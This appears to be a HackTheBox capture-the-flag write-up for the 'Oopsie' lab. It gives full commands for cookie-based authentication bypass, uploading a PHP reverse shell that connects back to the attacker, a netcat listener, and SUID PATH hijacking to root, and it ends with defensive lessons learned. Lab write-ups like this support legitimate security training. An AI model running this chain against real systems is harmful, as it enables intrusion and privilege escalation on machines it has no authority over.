# Oopsie — HackTheBox Writeup

**Platform:** HackTheBox · Starting Point  
**Tier:** 1 | **Difficulty:** Easy | **OS:** Linux  
**Techniques:** Cookie Manipulation · File Upload · PHP Reverse Shell · SUID PATH Hijacking

---

## Overview

Oopsie is a Linux machine where the attack chain combines several weak points:
1. Cookie manipulation to bypass authentication and access the upload page
2. Uploading a PHP reverse shell (no file type filtering)
3. Finding cleartext credentials in `db.php`
4. Privilege escalation via PATH hijacking on a SUID binary

---

## Vulnerabilities found

- **Cookie Manipulation** — the `role` and `user` cookies were not validated server-side. Changing `role=guest` to `role=admin` and setting the admin's user ID granted access to restricted features
- **Unrestricted File Upload** — the upload page accepted PHP files, allowing a reverse shell to be uploaded and executed via browser
- **Hardcoded credentials in db.php** — the file contained robert's password in cleartext: `M3g4C0rpUs3r!`
- **SUID + PATH Hijacking** — the binary `/usr/bin/bugtracker` had the SUID bit set (owner: root) and called `cat` without an absolute path, making it vulnerable

---

## Steps

### 1. Directory enumeration with Gobuster

I scan for hidden directories on the web server:

```bash
gobuster dir -u http://10.129.2.82 -w /usr/share/wordlists/dirb/common.txt
```

Directories found: `/uploads`, `/cdn-cgi/login`, `/css`, `/js`, `/images`

---

### 2. Login as Guest and collect cookies

I log in as Guest to get session cookies:

```bash
curl -s -c cookies.txt 'http://10.129.2.82/cdn-cgi/login/?guest=true' -L
cat cookies.txt
# role=guest, user=2233
```

---

### 3. Finding the Administrator ID

I browse to the accounts page to find the admin's Access ID:

```
/cdn-cgi/login/admin.php?content=accounts&id=1
# Admin Access ID found: 34322
```

---

### 4. Cookie manipulation to access admin features

I modify the cookies to impersonate the administrator:

```bash
sed -i 's/guest/admin/' cookies.txt
sed -i 's/2233/34322/' cookies.txt
# Result: role=admin, user=34322
```

I now have access to the upload page. ✅

---

### 5. Preparing and uploading the PHP reverse shell

I copy and modify the PHP reverse shell from Kali's webshells:

```bash
cp /usr/share/webshells/php/php-reverse-shell.php /tmp/shell.php
# Edit: $ip = 'YOUR_VPN_IP'; $port = 4444;
```

Upload the file:

```bash
curl -s -b cookies.txt -F 'name=test' -F 'fileToUpload=@/tmp/shell.php' \
'http://10.129.2.82/cdn-cgi/login/admin.php?content=uploads&action=upload'
```

---

### 6. Netcat listener and triggering the shell

**Terminal 1 — Start listener:**
```bash
nc -lvnp 4444
```

**Terminal 2 — Trigger the shell:**
```bash
curl -s -b cookies.txt 'http://10.129.2.82/uploads/shell.php'
```

Shell received as `www-data`. ✅

---

### 7. Shell stabilization and finding robert's credentials

I upgrade to a full TTY:

```bash
python3 -c 'import pty;pty.spawn("/bin/bash")'
```

I find robert's password in the database config file:

```bash
cat /var/www/html/cdn-cgi/login/db.php
# Password: M3g4C0rpUs3r!

su robert
# Password: M3g4C0rpUs3r!
```

---

### 8. User flag

```bash
cat /home/robert/user.txt
# USER FLAG OBTAINED ✅
```

---

### 9. Finding the vulnerable SUID binary

I search for files belonging to the `bugtracker` group with the SUID bit set:

```bash
find / -group bugtracker 2>/dev/null
# Found: /usr/bin/bugtracker (SUID root)
```

The binary calls `cat` without an absolute path — vulnerable to PATH hijacking.

---

### 10. PATH hijacking for root

I create a malicious `cat` in a directory I control, then modify PATH so the system finds mine first:

```bash
mkdir /tmp/robert
echo '/bin/sh' > /tmp/robert/cat
chmod +x /tmp/robert/cat
export PATH=/tmp/robert:$PATH

/usr/bin/bugtracker
# Bug ID: 1
# Root shell obtained! uid=0(root)

cat /root/root.txt
# ROOT FLAG OBTAINED ✅
```

---

## Command summary

```bash
# 1. Directory enumeration
gobuster dir -u http://10.129.2.82 -w /usr/share/wordlists/dirb/common.txt

# 2. Guest login + collect cookies
curl -s -c cookies.txt 'http://10.129.2.82/cdn-cgi/login/?guest=true' -L

# 3. Cookie manipulation
sed -i 's/guest/admin/' cookies.txt
sed -i 's/2233/34322/' cookies.txt

# 4. Prepare reverse shell
cp /usr/share/webshells/php/php-reverse-shell.php /tmp/shell.php
# Edit: $ip = 'YOUR_VPN_IP'; $port = 4444

# 5. Upload reverse shell
curl -s -b cookies.txt -F 'name=test' -F 'fileToUpload=@/tmp/shell.php' \
'http://10.129.2.82/cdn-cgi/login/admin.php?content=uploads&action=upload'

# 6. Start listener + trigger shell
nc -lvnp 4444
curl -s -b cookies.txt 'http://10.129.2.82/uploads/shell.php'

# 7. Stabilize shell
python3 -c 'import pty;pty.spawn("/bin/bash")'

# 8. Find robert's credentials
cat /var/www/html/cdn-cgi/login/db.php
su robert  # Password: M3g4C0rpUs3r!

# 9. User flag
cat /home/robert/user.txt

# 10. PATH hijacking
mkdir /tmp/robert
echo '/bin/sh' > /tmp/robert/cat && chmod +x /tmp/robert/cat
export PATH=/tmp/robert:$PATH
/usr/bin/bugtracker

# 11. Root flag
cat /root/root.txt
```

---

## Lessons learned

- **Cookie manipulation** — cookies must never be used to control privileges without server-side validation. An attacker can freely modify them with tools like Cookie-Editor or curl
- **Unrestricted file upload** — never allow PHP file uploads without extension and content validation. The `/uploads` directory should never execute scripts
- **Hardcoded credentials** — `db.php` contained the password in cleartext. Always use environment variables or protected config files for credentials
- **Shell stabilization** — a non-interactive shell is limiting. `python3 -c 'import pty;pty.spawn("/bin/bash")'` upgrades it to a full TTY
- **SUID + PATH hijacking** — a SUID binary that calls commands without absolute paths is vulnerable. Modifying the PATH variable can make it execute arbitrary code with root privileges
- **Gobuster** — directory enumeration is always the first critical step. It revealed both `/cdn-cgi/login` and `/uploads`, both essential for the attack

---

*Writeup by Olga · HackTheBox Starting Point Tier 1 · 2026*
